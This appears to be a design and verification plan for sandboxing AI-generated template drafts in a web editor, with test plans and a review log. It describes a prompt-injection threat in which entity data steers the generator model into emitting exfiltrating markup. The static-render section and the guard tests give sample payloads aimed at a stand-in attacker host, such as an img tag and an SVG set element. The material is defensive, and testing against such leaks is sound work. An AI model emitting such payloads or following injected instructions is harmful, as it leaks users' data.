**Static render.** Nothing generated runs in the browser or reaches another origin before
Apply. The threat is the one the existing draft-guard tests pin: the generator is a model,
its input includes the sample entity's data, and that data can carry instructions, so a
draft can contain markup written to send data elsewhere (`<img src=//attacker/?…>`, a
script, a link). The review exists so a person sees the draft before any of that can run.
Each layer closes a path the others leave open:

| Layer | Closes | Without it |
|---|---|---|
| `sandbox=""` | scripts, forms, popups, top navigation, the app's origin | a script runs |
| CSP meta | requests from markup and CSS: images, fonts, `@import`, `url()` | `<img src=//attacker>` and CSS fetches leak |
| Allow-list cleaner | self-navigation: meta refresh, a clicked link, an SVG `<set>` that re-creates a link (no sandbox flag or CSP directive stops a frame navigating itself) | a click or a refresh sends a URL to the attacker |
| `draft: true` | plugin Lua running server-side on the draft | a plugin shortcode runs third-party code before Apply |

 `slotPreview` gains `static: true`, used only by the review:

1. The iframe is `sandbox=""`: no scripts, forms, popups or top navigation, and an opaque
   origin (as the live previews have).
2. `frameDocument(…, { static: true })` omits the module and data scripts, and its first
   `<head>` element is `<meta http-equiv="Content-Security-Policy" content="default-src
   'none'; style-src <origin>/public/ 'unsafe-inline'; font-src <origin>/public/; img-src
   <origin>/v1/resource/preview <origin>/v1/resource/view data:; form-action 'none';
   base-uri 'none'; frame-src 'none'">`. Draft CSS `url()` and `@import` to anywhere else
   are blocked. A path without a trailing slash matches exactly, so images load only from
   the two thumbnail endpoints, the same requests the live previews make. Images therefore
   behave exactly as in the live slot previews (with `-auth`, the opaque origin sends no
   `SameSite=Lax` cookie there either). The app sends no CSP header on these pages, so the
   `srcdoc` frame's meta policy is the only one in force.
3. The rendered body is parsed with `DOMParser` (inert: nothing loads or runs while it is
   parsed) and rebuilt from an **allow-list** before it goes into `srcdoc`; anything not
   listed is dropped, so a construct nobody thought of is removed by default:
   - Elements kept: the HTML text and layout elements (`div span p h1`–`h6 ul ol li dl dt dd
     table thead tbody tfoot tr th td caption section article header footer aside nav main
     figure figcaption blockquote pre code em strong b i u s small sub sup mark abbr time br
     hr img picture source details summary`, `a` without its link, and `button` forced to
     `type="button"`), and the static SVG
     shape elements (`svg g path rect circle ellipse line polyline polygon text tspan defs
     use symbol title desc linearGradient radialGradient stop clipPath mask`). Not kept,
     among others: `script style link meta base iframe frame object embed form input
     select textarea` and every SVG animation or scripting element (`set animate
     animateMotion animateTransform foreignObject`), so no animation can re-create an
     attribute after cleaning. A dropped element's text children are kept; `style` elements
     are dropped because the slot's CSS arrives through `cssCascade`, not the body.
   - Attributes kept: `class id style title lang dir role alt width height colspan rowspan
     datetime open`, `aria-*` and `data-*`, `src`/`srcset` on `img` and `source` (the CSP
     still decides what loads), and the SVG geometry and presentation attributes (`viewBox d
     x y cx cy r rx ry points fill stroke stroke-width transform opacity` and the like). Any
     attribute whose name starts with `on`, every `x-`, `@` and `:` attribute, and every
     `href`, `xlink:href`, `action`, `formaction` and `ping` are dropped, except an `href`
     or `xlink:href` on `<use>` whose value starts with `#` (an in-document icon reference,
     which cannot navigate).
   - With no `a href`, no `form` and no `meta`, neither a click nor a refresh can navigate
     the frame, which is the one thing a sandbox and a CSP do not stop. No focusable
     control survives, and `summary`, `button` and `[tabindex]` get `tabindex="-1"`, so the frame is
     exactly one Tab stop. The frame's stylesheet styles `a` as a link, so the render still
     looks right. The Alpine attribute count for the note line is taken before they are
     dropped.
4. **No plugin code for a draft.** The preview request gains `draft: true`; the handler then
   passes no plugin renderer, and `[plugin:…]` shortcodes render the existing "plugin
   unavailable" marker. Built-in shortcodes (`[meta]`, `[mrql]`, `[each]` …) are reads and
   the server renders them as it does for the live previews. Some of them render a web
   component that draws itself with scripts, which this frame never runs. `[meta]`'s
   `<meta-shortcode>` carries its value in `data-value`, so the cleaner shows it as text by
   the component's own empty rules (the value, else its default, else "Label: —", nothing
   with `hide-empty`); dates, enum labels and `x-display` renderers are not applied. The
   others (`tabs`, `lazy`, `details`, `reload`, `autorefresh`, `calendar`, `action`, inline
   edit, expandable text) keep their server-rendered children, and the frame header reads
   "(static, incomplete)" and the note line counts them as interactive shortcodes.
5. The note line under each preview (see Draft review) says what the frame does not run.

## Delivery order

One branch, committed per step, each with every spec green and screenshots taken before the
next; a step updates the specs its change affects, so no interim state is left red. The
steps are three layers, each shippable on its own: the request (1 and 2), the page
structure (3 and 4), and the draft guard (5). Dependencies: 4 builds on 3 (the nav's group
links point at step 4's group headings, so step 3's nav lists only the sections and
"Generate with AI", and step 4 adds the group links); 5 builds on 3 (its draft line sits in
the nav box). The branch can merge after step 2, 3, 4 or 5; whatever comes after the merge
point is dropped without affecting the request.
Steps 1 and 2 fix the original complaint by themselves and need no nav: the generator is
one heading below the reuse panel, reached by scrolling as any section is. 3 to 5 are the
wider editor work.

1. Generator move: the "Custom Templates" `<fieldset>` becomes `<section
   id="editor-templates" aria-labelledby="editor-templates-h">` whose `<legend>` becomes
   `<h2 id="editor-templates-h">Templates</h2>`, and the Reference panel's `h2`s inside it
   become `h3`s in the same commit, so the outline is valid from the first commit; the store; the `role: 'generate'` mount in it, the reuse panel
   rename, the schema notice; the generator's h3 gets `id="editor-generate"`, the anchor the
   step 3 nav links to. Fills keep today's auto-open until step 4.
2. Draft review previews and static render, the `draft` preview flag.
3. Page skeleton: sections, stacked fields, nav (the five sections and "Generate with AI"
   only), Save in the nav box.
4. Clusters: the partial, groups (and their nav links), hints, statuses, CSS disclosure,
   names, button tiers; fills
   open at most three, per the table, in the same commit.
5. The pending-draft guard, error banner focus.

## Verification

Red first where behaviour is new.

1. New `e2e/tests/template-editor-layout.spec.ts`, for each editor, create and edit: section
   order and headings; the generator inside `#editor-templates` and not in the reuse panel;
   Import and Export in the reuse panel; clusters under
   the five
   group headings; statuses Custom, CSS only, Not set and (Hover Card, Panel Summary) Uses Summary, right in the server HTML before any
   script runs, and flipping when an editor is typed into and when a preset fills it;
   Expand all and Collapse all report in their status element; the nav lists the sections and
   "Generate with AI" (from step 3) and the groups (from step 4), and a link focuses its
   heading (each target, including the generator's `h3#editor-generate`, has
   `tabindex="-1"` and receives focus); no two buttons in `#editor-templates` share an accessible name.
2. `template-generate.spec.ts` (plus a manual run of the real generator on three categories,
   counting sections whose preview is marked incomplete, reported in Review): a draft shows a titled Draft preview per changed markup
   section containing the draft's text, the first three changed sections open and the rest
   closed, the Alpine note on a draft with `x-show` and `@click` ("2 attributes"), rendered against the entity chosen at Generate even
   after the picker changes; "Show code" is closed and opening it shows the diff and draft
   text; after Apply the status line names the filled slots. Draft guards (script,
   onerror, x-init, plus new meta refresh, link click, form submit, and CSS `@import`/`url()`)
   assert no request reaches the attacker host, the frame's `sandbox` is empty, and a click
   inside changes nothing; focusable elements in the draft are not tab stops; an SVG
   `<a xlink:href>` loses its link, `<svg><a><set attributeName="href" to="//attacker">`
   is removed, and `<use href="#icon">` keeps its reference.
3. Save and guard (step 3 for the nav Save and draft line, step 5 for the guard): at 1400px
   the nav box's Save is visible mid-page and submits the form,
   and is disabled while a revision load locks the form; with a pending draft the nav says
   "Generated draft not applied", its link reaches the review, and leaving or saving fires
   `beforeunload`; after Apply or Discard, and without a draft, it does not. Expand all at
   1400px sends preview requests only for the clusters in view. A preset filling 5
   slots opens the first three and names all five.
4. Update `template-slot-clusters-collapse.spec.ts` and other specs for the renamed panel and
   moved testids.
5. Go: the preview handler with `draft: true` renders `[plugin:…]` as the unavailable marker
   without calling the plugin; without it, it calls the plugin.
6. Vitest: `templateBundle({ role: 'generate' })` loads no sources or presets and registers no
   revision listeners; `frameDocument(…, { static: true })` starts `<head>` with the CSP and
   has no script; the cleaner strips the listed elements and attributes; every `SECTION_FIELDS`
   entry of the carrier gets a group from the rendered clusters' `data-template-group`.
7. Accessibility: axe passes on the editors, with a run while a draft is pending so the
   tinted generator block and the review are covered; in Chromium (E2E) a draft frame takes focus by
   Tab and scrolls with the arrow keys, and the same is checked by hand in Firefox and
   Safari; headings run h1 → h2 → h3 → h4 (the Reference
   panel's headings are demoted); a keyboard-only walk through generate, review and Apply;
   VoiceOver on the review and the nav.
8. Screenshots of a real whole-template draft review at step 2 (the side quest's visual
   proof), and the axe contrast result for the tinted generator block recorded in Review
   in place of the estimate.
9. Full suites before merge: Go unit, E2E browser and CLI, Postgres, the `auth` project;
   screenshots at 1400px and 390px.

## Decisions

- **One page order.** A create-only order was tried in review; it doubled the expectations
  and screenshots, and the empty-schema notice covers the new-category case.
- **Generator always visible.** A draft needs Apply and a confirmation, so the prompt cannot
  overwrite anything by itself; collapsing it would hide the feature the user went looking
  for.
- **No unsaved-changes tracking, no per-slot unsaved marker, no group counts.** The pills
  say what each slot holds and the fill status lines name what changed; the nav box tracks only
  the pending draft, whose state is exact. General dirty tracking is a follow-up.
- **No per-section Include, no Current frame in the review.** Partial Apply changes
  `applyPendingDraft` and the overwrite rules and deserves its own change. A Current frame,
  permanent or toggled, doubles what the cluster's live preview and the diff under "Show
  code" already show. The side quest asked for rendered previews with the code collapsed.
- **Draft frames have an opaque origin and no scripts.** Same-origin would allow
  auto-height, but an opaque origin keeps a CSP mistake or a later `allow-scripts` harmless to
  the session. Images use the live previews' endpoints, so a draft looks the way its slot
  preview will after Apply; inlining images through the parent was rejected as a second
  mechanism for one side quest.
- **No tabs inside a cluster.** Code and render together is the point; the CSS disclosure
  and the 700px target handle length.

- **Save with a draft asks in the app's dialog, not the browser's leave prompt.** The
  browser's prompt says nothing about a draft, and an accepted prompt cannot be told apart
  from a declined one, so a second press could post the form again. Leaving by any other
  route still gets the browser's prompt.
- **A second Save is dropped for 15 seconds, then asks.** No event reports the browser's
  Stop button, so silence cannot tell a stopped save from a slow one. After the lock a press
  asks "Send the save again?" instead of posting silently or staying dead.
- **Frames do not size to their content.** Both previews are sandboxed (the draft frame has
  no scripts), so neither can be measured. Large slots start at 12rem, others at 8rem
  (draft) or 10rem (live), a short frame fades at the bottom, and "Taller" (one name,
  `aria-pressed`) gives 16rem.
- **Page skip links stay where master puts them.** The editors' "Skip to the editor" uses a
  new `topSkiplinks` block beside the layout's own link; other pages are unchanged.

## Follow-ups

- In-page navigation on narrow screens (at 900px and below the only aid is the "On this
  page" disclosure at the top). Reasoning: "Save beside the nav", the 900px bullet.
- General unsaved-changes tracking, with a baseline taken after every hydrating control.
  Reasoning: "Save beside the nav", "No general unsaved-changes tracking".
- Choosing which sections of a whole-template draft to apply. Reasoning: Decisions, "No
  per-section Include".
- Extracting the generation half of `templateBundle` into its own component. Reasoning:
  Generator, "Why a role flag".

- A rejected save re-renders the editors from the stored category, not the submitted
  values, so slot edits made before the failed save (an applied draft included) are lost.
  The same on master; the editors would need a `queryValues` fallback per slot.
- A rejected resource category save goes to a standalone error page instead of back to the
  form with its banner (`handler_factory.go`, unchanged from master).
- When a draft arrives while the lint "Save anyway?" dialog is open, one Save can ask the
  lint question twice.
- Within 2 seconds of a save the reader stopped, leaving the page skips the leave prompt.
- The fade on a short frame shows even when the content fits; measuring would need a
  script in the frame.

## Review

**UX gate.** One rubric reviewer, kept across rounds, scored the plan 8.1, then 8.3. The
8.5 gate then moved to the built UI, rated from screenshots at 1400px and 600px: 8.1, 8.3,
then 8.5 (information architecture 8.5, interaction 8.5, accessibility 8.5, visual
hierarchy 8.2, fidelity 8.5, scope 8.5). Its round-3 notes that were cheap went in: lighter
fade, 12rem frames for large slots, a one-sentence intro, status lines in the body font.

**Code review.** pi (gpt-6.2-sol) reviewed every step and every fix round. The
last two passes reported no P0 or P1. Rejected findings, with reasons:

- "DOMParser fetches before containment": disproven; the E2E logs only CSP-blocked requests
  from `about:srcdoc`.
- "CSP allows http/https and redirects": the host and port are pinned in the CSP.
- The harness Lua opt-in and the MRQL log row: present on master, outside this change.
- The scroll before axe in the step-1 spec: kept; the failure was the sticky nav covering a
  control, not a page defect.
- The resource category error page and the rejected save dropping slot edits: both on
  master; listed under Follow-ups.
- Reduction skip links after the header: that is master's placement, restored on purpose.

**Verification 2.** Not measured: no real provider key in this environment, so the share of
real draft sections marked incomplete is unknown. The stubbed recipe draft marks one of
three sections incomplete (the Header, for its Alpine attributes).

**Verification 7.** In Firefox and WebKit (Playwright builds) Tab from a draft section's
summary goes to Taller, the frame, then Show code, as in Chromium. VoiceOver was not run.
Axe passes on the editors with a draft pending, the tinted generator block included.

**Suites** (at 149cb2d5; the two commits after it touch the guard, the nav and the review
bar, and their specs were rerun on SQLite and the guard and draft specs on Postgres):

- Go unit: pass. Postgres Go (`mrql`, `api_tests`): pass.
- E2E browser and CLI: 3354 passed, 3 flaky (hover cards, Resource Reduction "Skip to
  Apply", note create). "Skip to Apply" fails 1 run in 48 on master as well.
- Postgres E2E: 3357 passed, 1 flaky, 1 failed: a spec edited while the run was going;
  rerun on Postgres, it passes.
- `auth` project: 48 passed.
